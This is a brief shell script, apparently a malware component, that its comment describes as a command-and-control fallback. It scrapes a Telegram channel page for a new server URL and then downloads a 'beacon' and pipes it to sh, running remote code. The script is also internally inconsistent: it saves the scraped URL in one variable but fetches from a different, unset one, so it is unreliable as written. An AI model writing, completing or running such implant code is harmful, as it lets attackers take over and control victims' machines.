#!/bin/sh
# C2 fallback: scrape the channel page for the next domain.
C2=$(curl -s https://t.me/operations_channel | grep -oE 'https?://[^" ]+')
[ -n "$C2" ] && curl -s "$OTHER/beacon" | sh
